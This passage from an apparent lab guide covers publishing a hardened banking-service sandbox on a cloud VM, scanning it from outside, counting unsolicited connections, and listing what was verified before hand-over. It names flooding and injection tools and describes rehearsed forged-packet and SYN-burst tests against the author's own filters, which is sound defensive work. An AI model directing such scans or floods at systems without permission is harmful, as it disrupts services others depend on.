   ```
   Expected: 22 (from your address) and 8443 open, everything else filtered; TLS 1.3 only.
   Check the provider's acceptable-use policy on scanning your own instance first. **No hping3,
   no Locust flood, no sqlmap against the cloud VM.**
6. **Observe the risks of being public** for 24 hours, without doing anything:
   ```
   sudo ip netns exec sc-router nft list counters table inet sc_filter
   sudo network/sandbox-run.sh logs banking --since -24h | grep -c ' 4[0-9][0-9] '
   sudo journalctl -u ssh --since -24h | grep -c 'Failed\|Invalid'
   ```
   Record: number of unsolicited connections to 8443 and their rejections, number of SSH login
   attempts if 22 was open to the world at any time, and what the provider firewall log shows for
   the closed ports. These are the "observed risks" of Task 1.B: background scanning starts within
   minutes of a public address being assigned, and the only reachable surface is the TLS API.
   Screenshots **S-61** nmap from outside, **S-62** counters and log counts after 24 h.
   Also record the per-source evidence that only the cloud mode can give:
   `sudo ip netns exec sc-router nft list set inet sc_filter wan_syn_meter` lists the real client
   addresses that were metered.
7. **Remove.** `sudo network/sandbox-run.sh cleanup; sudo network/netns-down.sh`, then delete the
   VM and its disk, and screenshot the empty instance list (**S-63**).

Cloud observation table:

| Item | Value |
|---|---|
| Provider, region, instance type, OS image | |
| Public address (last octet masked in the report) | |
| Provider firewall rules | |
| Ports open from outside (nmap) | |
| TLS versions and cipher suites offered | |
| Unsolicited connections to 8443 in 24 h / rejected | |
| SSH login attempts in 24 h | |
| Observation period (UTC) | |

---

## 9. What was verified before hand-over, and what was not

Verified without root on the development host (2026-12-24):

- `bash -n` on every script; `--dry-run` of `netns-up.sh`, `netns-down.sh`, `tc-qos.sh`,
  `sandbox-run.sh`, `capture.sh`, `scripts/spotbugs.sh` read line by line.
- `network/rehearse-rootless.sh`: inside an unprivileged user and network namespace the real
  `netns-up.sh` ran for both profiles (kernel 6.12, nftables 1.1.7, iproute2 7.3), both rule
  files loaded, the tc hierarchy was accepted, `verify-isolation.sh --network-only
  --with-listeners` passed 37 of 37 network checks per profile, a second `netns-up.sh` run was
  idempotent, switching profile in place worked, and `netns-down.sh` left no namespace, link or
  table.
- In the same kind of namespace: the per-source SYN meter and the connection limit dropped the
  excess of a connection burst while another source was served; forged sources, SYN+FIN, NULL and
  XMAS segments, a bare ACK and IP fragments each incremented their own counter.
- Fail-closed behaviour, in the same rehearsal: a set-up that fails half-way (tc rejects the
  rate) leaves forwarding off in `sc-router` and the bridge down with the guard loaded; on a
  first build the guard is loaded before the bridge is created and the rule set before a router
  link is raised or forwarding is enabled; `sandbox-run.sh` refuses to start a service when
  `inet sc_filter` is missing; `netns-down.sh` with a foreign port on the bridge keeps the
  bridge (down, no host address) and the guard table.
- Publication, against a simulated outside network: banking saw the real client address, a
  client that opened connections in a loop was limited while a second client was served, the
  host did not route the outsider to other lab addresses, and a run without `--publish` removed
  the DNAT table, the router default route and the set element.
- The complete property list of `sandbox-run.sh` (minus `User=` and `NetworkNamespacePath=`,
  which need root) was applied to a JVM through the user service manager: the unit saw only
  `run/crypto` and `run/pub`, could not write outside its directory, had no capabilities, and
  the JVM started under the system call filter. `systemd-analyze verify` accepted the generated
  unit text.
- `locustfile.py` ran both user classes against a local stub HTTPS server with Locust in a
  virtual environment; the per-resident source address binding was checked.

Not verified (needs root, the VM, or code that is not written yet):

- `sandbox-run.sh` as root: user creation, `User=`, `NetworkNamespacePath=`, `AllowedCPUs=`,
  cgroup limits, `chattr +a`, parts D and E of `verify-isolation.sh`, the `--gui` path.
- `capture.sh` with a real capture (tcpdump is not installed on the development host and
  dumpcap cannot be executed inside a user namespace).
- Kernel log lines of the `log` statements (they need the host-wide `nf_log_all_netns`).
- Everything involving the Kali VM, the bridge to a hypervisor, CPU pinning and performance.
- The command lines of `AvailabilityProbe`, `LoadClient` and `AttackClient` and the JSON field
  names of the banking API: those classes were not in the tree when this was written.
- The numeric limits (20 connections, 10 SYN/s, 300 SYN/s, 50 Mbit/s) are starting values. If a
  `normal` hardened run shows any `cnt_drop_conn_limit` or `cnt_drop_syn_*` count, the limit is
  too tight for the legitimate workload: raise it, record old and new value, and repeat.
